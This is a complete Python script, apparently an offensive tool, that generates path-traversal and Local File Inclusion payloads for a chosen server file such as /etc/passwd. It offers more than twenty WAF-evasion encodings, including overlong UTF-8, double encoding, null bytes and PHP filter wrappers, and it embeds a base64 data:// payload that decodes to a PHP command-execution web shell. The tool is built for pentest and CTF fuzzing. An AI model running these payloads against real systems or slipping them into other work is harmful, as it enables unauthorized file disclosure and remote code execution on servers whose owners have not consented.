#!/usr/bin/env python3
"""
LFI Payload Generator
----------------------
Generates Local File Inclusion / path traversal test payloads for a single
target file, with selectable encoding/bypass categories. For authorized
bug bounty / CTF / pentest use only.
"""

import argparse
import itertools
import sys
import urllib.parse

# ---------------------------------------------------------------------------
# Traversal depths to try for every payload
# ---------------------------------------------------------------------------
DEPTHS = range(1, 11)  # ../ x1 through x10


def traversal_prefixes():
    return ["../" * n for n in DEPTHS]


# ---------------------------------------------------------------------------
# Encoding / bypass categories. Each function takes a base payload
# (e.g. "../../../etc/passwd") and returns a list of variant strings.
# These are generic technique families seen across public WAF-bypass
# research (ModSecurity/Coraza/NAXSI-style rule engines, and the managed
# rulesets most cloud/CDN WAFs are themselves built on). None of these is a
# guaranteed bypass for any specific commercial product — vendors patch
# known tricks constantly — so treat this as a technique menu to probe with,
# not a magic key.
# ---------------------------------------------------------------------------

def enc_basic(p):
    return [p, "/" + p]


def enc_dotslash(p):
    """Obfuscated traversal sequences that defeat naive single-pass '../' stripping."""
    return [
        p.replace("../", "....//"),
        p.replace("../", "....\\/"),
        p.replace("../", "..;/"),
        p.replace("../", "..\\/"),
        p.replace("../", ".././"),
        p.replace("../", "...//"),
        p.replace("../", ".../.../"),
    ]


def enc_percent(p):
    """Single percent-encoding of . and /."""
    return [
        p.replace("../", "%2e%2e/"),
        p.replace("../", "..%2f"),
        p.replace("../", "%2e%2e%2f"),
        p.replace("../", "%2e%2e\\"),
    ]


def enc_double(p):
    """Double / triple URL-encoding (bypasses WAFs that decode only once)."""
    once = urllib.parse.quote(p, safe="")
    twice = urllib.parse.quote(once, safe="")
    thrice = urllib.parse.quote(twice, safe="")
    return [once, twice, thrice]


def enc_overlong(p):
    """Overlong / invalid UTF-8 encodings of '.' and '/'."""
    return [
        p.replace("../", "%c0%ae%c0%ae/"),
        p.replace("../", "%e0%80%ae%e0%80%ae/"),
        p.replace("../", "%c0%af"),
    ]


def enc_unicode(p):
    """Unicode / UTF-16-style encodings some normalizers mis-handle."""
    return [
        p.replace("../", "%u002e%u002e%u2215"),
        p.replace("/", "%u2215"),
    ]


def enc_case(p):
    """Case variation, for case-sensitive literal-string rules."""
    def alt(s):
        return "".join(c.upper() if i % 2 else c.lower() for i, c in enumerate(s))
    return [alt(p), p.upper()]


def enc_nullbyte(p):
    """Legacy null-byte truncation (only matters on PHP < 5.3.4)."""
    return [p + "%00", p + "\x00"]


def enc_control(p):
    """Control-char insertion inside keywords / between slashes (regex-breaking)."""
    return [
        p.replace("etc", "e%09tc").replace("passwd", "pass%09wd"),
        p.replace("/", "/%0a"),
        p.replace("/", "/%09"),
    ]


def enc_pad(p):
    """Padding / junk suffixes to dodge end-anchored or fixed patterns."""
    return [
        p + "%20",
        p + "/.",
        p + "#",
        p + "?",
        p + "\t",
        "/" * 3 + p.lstrip("/"),
        "." + p,
    ]


def enc_fragment(p):
    """Fragment known sensitive filenames to dodge single-string regex."""
    out = []
    if "etc/passwd" in p:
        out += [
            p.replace("etc/passwd", "etc/./passwd"),
            p.replace("etc/passwd", "etc//passwd"),
            p.replace("etc/passwd", "e%74c/passwd"),   # %74 = 't'
            p.replace("etc/passwd", "etc/passw%64"),   # %64 = 'd'
        ]
    return out


def enc_slashvariants(p):
    """Multiple/mixed slash variants — some normalizers only collapse one style."""
    return [
        p.replace("/", "//"),
        p.replace("/", "\\"),
        p.replace("../", "..//"),
        p.replace("../", "../\\"),
        p.replace("../", "..\\\\"),
        p.replace("/", "/%2e/"),          # inject /./  mid-path
    ]


def enc_semicolon(p):
    """Path-parameter / matrix-param injection (Java/Tomcat-style routing quirks,
    and generic ';'-based parsing confusion some proxies vs. apps disagree on)."""
    return [
        p.replace("/", ";/"),
        p.replace("../", "..;/"),
        p + ";",
        p + ";.css",       # trailing fake extension to dodge extension/content-type rules
        p + ";.png",
    ]


def enc_hexoctal(p):
    """Hex/octal byte-escape variants some parsers decode differently than the WAF."""
    return [
        p.replace("etc/passwd", "\\x65\\x74\\x63/passwd"),
        p.replace("../", "%5c..%5c"),       # backslash-percent mix
        p.replace("../", "..%c0%2e"),
        p.replace("../", "0x2e0x2e/"),
    ]


def enc_selfref(p):
    """Self-referential '.' padding and repeated-segment tricks that defeat
    regexes anchored on an exact traversal count or exact string length."""
    return [
        p.replace("../", "./.././"),
        p.replace("../", "../."),
        ("./" * 5) + p,
        p.replace("../", "..." + "/" * 1),
        p + "/" + "." * 3,
    ]


def enc_overflow(p):
    """Long junk-padding to probe fixed-length buffer / regex cutoffs some
    older WAF modules use (rules that only inspect the first N bytes)."""
    pad = "A" * 2048
    return [
        f"{pad}/../{p}",
        f"{p}?{pad}",
        f"{p}#{pad}",
    ]


def enc_html(p):
    """HTML entity encoding of '.' and '/' (decimal and hex entity forms)."""
    return [
        p.replace(".", "&#46;").replace("/", "&#47;"),
        p.replace(".", "&#x2e;").replace("/", "&#x2f;"),
        p.replace(".", "&period;"),
    ]


def enc_backslash(p):
    """Backslash-style escaping / separator swaps some parsers normalize
    differently than the proxy in front of them."""
    return [
        p.replace("/", "\\"),
        p.replace("../", "..\\"),
        p.replace("/", "\\/"),
        p.replace("/", "\\u002f"),
    ]


def enc_utf16(p):
    """UTF-16-flavored representations ('%u' code-unit form and literal
    \\u escapes) for normalizers that handle UTF-16 input differently."""
    return [
        p.replace(".", "%u002e").replace("/", "%u2215"),
        p.replace(".", "\\u002e").replace("/", "\\u002f"),
    ]


def enc_utf32(p):
    """UTF-32-flavored (4-byte codepoint) escape representations."""
    return [
        p.replace(".", "\\U0000002e").replace("/", "\\U0000002f"),
        p.replace(".", "%U0000002e").replace("/", "%U0000002f"),
    ]


def enc_mixed(p):
    """Mixed encoding: only some characters in the payload are percent-
    encoded while others stay literal, which defeats all-or-nothing decoders."""
    out = []
    # encode every other character
    chars = list(p)
    v1 = "".join(f"%{ord(c):02x}" if i % 2 == 0 else c for i, c in enumerate(chars))
    out.append(v1)
    # encode only dots
    out.append(p.replace(".", "%2e"))
    # encode only slashes
    out.append(p.replace("/", "%2f"))
    # encode dots as %2e but slashes as literal backslash
    out.append(p.replace(".", "%2e").replace("/", "\\"))
    return out


def enc_partial(p):
    """Partial encoding: encode only a prefix or suffix portion of the string,
    useful against WAFs that only fully normalize the first/last N bytes."""
    out = []
    half = len(p) // 2
    head, tail = p[:half], p[half:]
    out.append(urllib.parse.quote(head, safe="") + tail)
    out.append(head + urllib.parse.quote(tail, safe=""))
    return out


def enc_base64(p):
    """Base64-wrapped payload delivery (via PHP's base64-decode filter chain,
    and data:// wrapper), plus raw base64 for params the app may decode itself."""
    import base64
    raw_b64 = base64.b64encode(p.encode()).decode()
    return [
        raw_b64,  # in case a param is fed straight into base64_decode() before use
        f"php://filter/convert.base64-decode/resource=data:text/plain;base64,{raw_b64}",
        f"data://text/plain;base64,{base64.b64encode(('<?php readfile(\"/' + p.lstrip('/') + '\"); ?>').encode()).decode()}",
    ]


def enc_wrapper(p):
    """PHP wrapper payloads + case/encoding obfuscation of the wrapper scheme."""
    base = [
        f"php://filter/convert.base64-encode/resource={p}",
        f"php://filter/read=convert.base64-encode/resource={p}",
        "php://input",
        "data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8+",
    ]
    out = list(base)
    for b in base:
        if "php://" in b:
            out.append(b.replace("php://", "PHP://"))
            out.append(b.replace("php://", "pHp://"))
            out.append(b.replace("php://", "php:/%2f"))
            out.append(b.replace("php://", "php:%2f%2f"))
    return out


ENCODERS = {
    "basic":    enc_basic,
    "dotslash": enc_dotslash,
    "percent":  enc_percent,
    "double":   enc_double,
    "overlong": enc_overlong,
    "unicode":  enc_unicode,
    "case":     enc_case,
    "nullbyte": enc_nullbyte,
    "control":  enc_control,
    "pad":      enc_pad,
    "fragment": enc_fragment,
    "slash":    enc_slashvariants,
    "semicolon": enc_semicolon,
    "hexoctal": enc_hexoctal,
    "selfref":  enc_selfref,
    "overflow": enc_overflow,
    "html":     enc_html,
    "backslash": enc_backslash,
    "utf16":    enc_utf16,
    "utf32":    enc_utf32,
    "mixed":    enc_mixed,
    "partial":  enc_partial,
    "base64":   enc_base64,
    "wrapper":  enc_wrapper,
}

ENCODER_HELP = ", ".join(ENCODERS)


def generate(target_file, encodings):
    target_file = target_file.lstrip("/")
    payloads = []

    for depth_prefix in traversal_prefixes():
        base = f"{depth_prefix}{target_file}"
        for name in encodings:
            fn = ENCODERS[name]
            if name == "wrapper":
                payloads.extend(fn(target_file))  # wrapper doesn't need ../ depth
            else:
                payloads.extend(fn(base))

    # de-dupe, preserve order
    seen = set()
    unique = []
    for p in payloads:
        if p and p not in seen:
            seen.add(p)
            unique.append(p)
    return unique


EXAMPLES = """\
examples:
  python3 lfi.py etc/passwd
      Basic traversal payloads (depths 1-10) against /etc/passwd

  python3 lfi.py etc/passwd -e double,overlong,unicode
      Encoding-bypass variants only (double-encode, overlong UTF-8, unicode)

  python3 lfi.py etc/passwd -e all -o payloads.txt
      Every category, saved to a file for Burp Intruder / ffuf

  python3 lfi.py windows/win.ini -e dotslash,percent,case
      Windows target file, a few specific bypass categories
"""


def main():
    parser = argparse.ArgumentParser(
        description="Generate LFI payloads for one target file with selectable encodings.",
        epilog=EXAMPLES,
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    parser.add_argument("target", help="target file path, e.g. etc/passwd")
    parser.add_argument("-e", "--encodings", default="basic",
                         help=f"comma-separated categories, or 'all' (default: basic). "
                              f"choices: {ENCODER_HELP}")
    parser.add_argument("-o", "--out", default=None,
                         help="write payloads to file instead of stdout")
    args = parser.parse_args()

    if args.encodings == "all":
        encodings = list(ENCODERS)
    else:
        encodings = [e.strip() for e in args.encodings.split(",") if e.strip()]
        bad = [e for e in encodings if e not in ENCODERS]
        if bad:
            parser.error(f"unknown encoding(s): {', '.join(bad)}. choices: {ENCODER_HELP}, all")

    payloads = generate(args.target, encodings)
    output = "\n".join(payloads)

    if args.out:
        with open(args.out, "w") as f:
            f.write(output + "\n")
        print(f"[+] Wrote {len(payloads)} payloads to {args.out}", file=sys.stderr)
    else:
        print(output)


if __name__ == "__main__":
    main()